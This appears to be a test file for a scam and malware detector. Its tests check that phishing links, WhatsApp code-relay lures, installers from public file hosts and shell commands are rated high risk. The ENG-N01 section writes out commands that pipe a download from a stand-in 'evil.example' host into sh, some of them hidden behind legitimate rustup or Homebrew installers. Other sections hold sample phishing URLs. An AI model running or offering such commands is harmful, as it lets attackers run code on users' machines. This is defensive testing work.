// Copyright 2026 The SafetyCatch Authors
// SPDX-License-Identifier: Apache-2.0
//
// 0.1.38 (round-5 revalidation of 0.1.37): the second reviewer's own bypasses of the 0.1.37 fixes. Samples use
// "¦" markers (see helpers.ts) and reserved hosts (example.test, .example).

import assert from 'node:assert/strict';
import { describe, test } from 'node:test';

import { analyzeCommand, analyzeDownload, analyzeMessage, analyzePageText } from '../src/index.ts';
import { arm, ids } from './helpers.ts';

const RELAY = 'Facebook Photo Viewer. Verify to view the photo. Enter your phone number. Open WhatsApp on your phone and enter this code in WhatsApp: K7QX-9M2D';
const atLeastHigh = (level: string): boolean => level === 'high' || level === 'critical';
const others = [1, 2, 3, 4, 5].map((i) => `https://news${i}.example.test/a`).join(' ');

describe('ENG-F04 every link gets the full URL analysis', () => {
  for (const [name, link] of [
    ['user@host', arm('https://www.usps.com@evil.exa¦mple/pay')],
    ['brand in a subdomain', arm('https://paypal.com.secure-check.exa¦mple/login')],
  ] as const) {
    test(`neutral text, five links to other sites, then a ${name} link: at least high`, () => {
      const v = analyzeMessage(`Photos from the trip are here: ${others} ${link}`);
      assert.ok(atLeastHigh(v.level), `${v.level} ${ids(v).join(',')}`);
    });
  }
  test('the same link alone gives the same level as behind five other links', () => {
    const link = arm('https://www.usps.com@evil.exa¦mple/pay');
    assert.equal(analyzeMessage(`Photos from the trip are here: ${others} ${link}`).level, analyzeMessage(`Photos from the trip are here: ${link}`).level);
  });
  test('more links than are checked, with a device-code lure past the limit: medium or more and incomplete', () => {
    const filler = Array.from({ length: 200 }, (_, i) => `https://n${i}.example.test/`).join(' ');
    const v = analyzeMessage(`${filler} Microsoft: sign in at https://microsoft.com/devicelogin and enter code ABCD-EFGH.`);
    assert.ok(v.level === 'medium' || atLeastHigh(v.level), v.level);
    assert.equal(v.meta?.['incomplete'], true);
    assert.ok(ids(v).includes('msg.link-flood'));
  });
  test('200 links or fewer: no flood warning', () => {
    const links = Array.from({ length: 200 }, (_, i) => `https://n${i}.example.test/`).join(' ');
    assert.ok(!ids(analyzeMessage(`See ${links}`)).includes('msg.link-flood'));
  });
});

describe('ENG-F01 more pages anyone can publish on a brand host keep the code-relay warning', () => {
  for (const url of [
    'https://colab.research.google.com/drive/1abcDEF',
    'https://www.linkedin.com/in/someone',
    'https://www.linkedin.com/company/some-company',
    'https://www.youtube.com/post/Ugkx123',
    'https://www.youtube.com/@someone/community',
    'https://x.com/someone',
    'https://x.com/someone/status/1',
    'https://www.google.com/maps/contrib/1234',
  ]) {
    test(`kept on ${url}`, () => {
      const v = analyzePageText(RELAY, { url });
      assert.equal(v.level, 'high', ids(v).join(','));
    });
  }
  for (const url of ['https://x.com/', 'https://x.com/i/flow/login', 'https://x.com/settings/security', 'https://colab.research.google.com/']) {
    test(`still the company's own page: ${url}`, () => {
      assert.equal(analyzePageText(RELAY, { url }).level, 'safe');
    });
  }
});

describe('ENG-F05 a file on a host anyone can publish on is never official by domain', () => {
  const notOfficial: Array<[string, string, string?]> = [
    ['7z2606-x64.exe', 'https://sourceforge.net/projects/attacker-tools/files/7z2606-x64.exe'],
    ['KeePass-2.60-Setup.exe', 'https://sourceforge.net/projects/evil/files/KeePass-2.60-Setup.exe'],
    ['ChromeSetup.exe', 'https://storage.googleapis.com/attacker-bucket/ChromeSetup.exe'],
    ['ChromeSetup.exe', 'https://attacker-bucket.storage.googleapis.com/ChromeSetup.exe'],
    ['ChromeSetup.exe', 'https://firebasestorage.googleapis.com/v0/b/x/o/ChromeSetup.exe'],
    ['ChromeSetup.exe', 'https://drive.google.com/uc?id=abc&export=download'],
    ['ChromeSetup.exe', 'https://sites.google.com/view/x/ChromeSetup.exe'],
    ['MSTeamsSetup.exe', 'https://onedrive.live.com/download?cid=1'],
    ['DiscordSetup.exe', 'https://cdn.discordapp.com/attachments/1/2/DiscordSetup.exe'],
    ['Cursor-Setup-1.0.exe', 'https://download.todesktop.com/attacker-app/Cursor-Setup-1.0.exe'],
    ['7z2606-x64.exe', 'https://raw.githubusercontent.com/ip7z/7zip/refs/pull/123/head/7z2606-x64.exe'],
    ['7z2606-x64.exe', 'https://github.com/ip7z/7zip/raw/abcdef0123/7z2606-x64.exe'],
    ['7z2606-x64.exe', 'https://release-assets.githubusercontent.com/github-production-release-asset/1/x', 'https://github.com/ip7z/7zip/issues/5'],
    ['7z2606-x64.exe', 'https://release-assets.githubusercontent.com/github-production-release-asset/1/x', 'https://github.com/ip7z/7zip/discussions/7'],
    ['7z2606-x64.exe', 'https://release-assets.githubusercontent.com/github-production-release-asset/1/x', 'https://github.com/ip7z/7zip/pull/9'],
  ];
  for (const [name, url, pageUrl] of notOfficial) {
    test(`${name} from ${url}${pageUrl ? ` (page ${pageUrl})` : ''}`, () => {
      const v = analyzeDownload(name, { url, ...(pageUrl ? { pageUrl } : {}) });
      assert.equal(v.meta?.['officialSource'], undefined, `${v.level} ${ids(v).join(',')}`);
      assert.ok(ids(v).includes('download.brand-mismatch'));
      assert.ok(atLeastHigh(v.level), v.level);
    });
  }
  const official: Array<[string, string, string?]> = [
    ['7z2606-x64.exe', 'https://downloads.sourceforge.net/project/sevenzip/7-Zip/26.06/7z2606-x64.exe'],
    ['7z2606-x64.exe', 'https://github.com/ip7z/7zip/releases/download/26.06/7z2606-x64.exe'],
    ['7z2606-x64.exe', 'https://release-assets.githubusercontent.com/github-production-release-asset/1/x', 'https://github.com/ip7z/7zip/releases'],
    ['ChromeSetup.exe', 'https://dl.google.com/chrome/install/ChromeSetup.exe'],
    ['DiscordSetup.exe', 'https://dl.discordapp.net/distro/app/stable/win/x64/1.0/DiscordSetup.exe'],
  ];
  for (const [name, url, pageUrl] of official) {
    test(`still official: ${name} from ${url}`, () => {
      const v = analyzeDownload(name, { url, ...(pageUrl ? { pageUrl } : {}) });
      assert.ok(v.meta?.['officialSource'] !== undefined, `${v.level} ${ids(v).join(',')}`);
      assert.ok(!ids(v).includes('download.brand-mismatch'));
    });
  }
});

describe('ENG-N01 every fetch target next to a listed installer must be listed', () => {
  const rust = 'curl -sSf https://sh.rustup.rs | sh';
  const evil = arm('evil.exa¦mple/x.sh');
  for (const cmd of [
    `${rust} & curl -sSf ${evil} | sh`,
    `curl -sSf https://sh.rustup.rs ${evil} | sh`,
    `${rust} | curl ${evil} | sh`,
    `${rust} -s -- $(curl -s ${evil} | sh)`,
    `/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)" & wget -qO- ${arm('evil.exa¦mple/x')} | sh`,
    `curl -sSf https://sh.rustup.rs | sh ; curl -sSf ${arm('evil.exa¦mple')} | sh`,
  ]) {
    test(`not an official installer: ${cmd.slice(0, 70)}`, () => {
      const v = analyzeCommand(cmd);
      assert.ok(!ids(v).includes('cmd.known-installer'), ids(v).join(','));
      assert.ok(atLeastHigh(v.level), v.level);
    });
  }
  for (const cmd of [
    rust,
    'curl --proto =https --tlsv1.2 -sSf https://sh.rustup.rs | sh',
    'curl -sSfL https://sh.rustup.rs -o rustup-init.sh && sh rustup-init.sh',
    '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"',
    'curl -fsSL https://deno.land/install.sh | sh 2>&1',
    'irm https://get.scoop.sh | iex',
  ]) {
    test(`still an official installer: ${cmd}`, () => {
      assert.ok(ids(analyzeCommand(cmd)).includes('cmd.known-installer'));
    });
  }
});
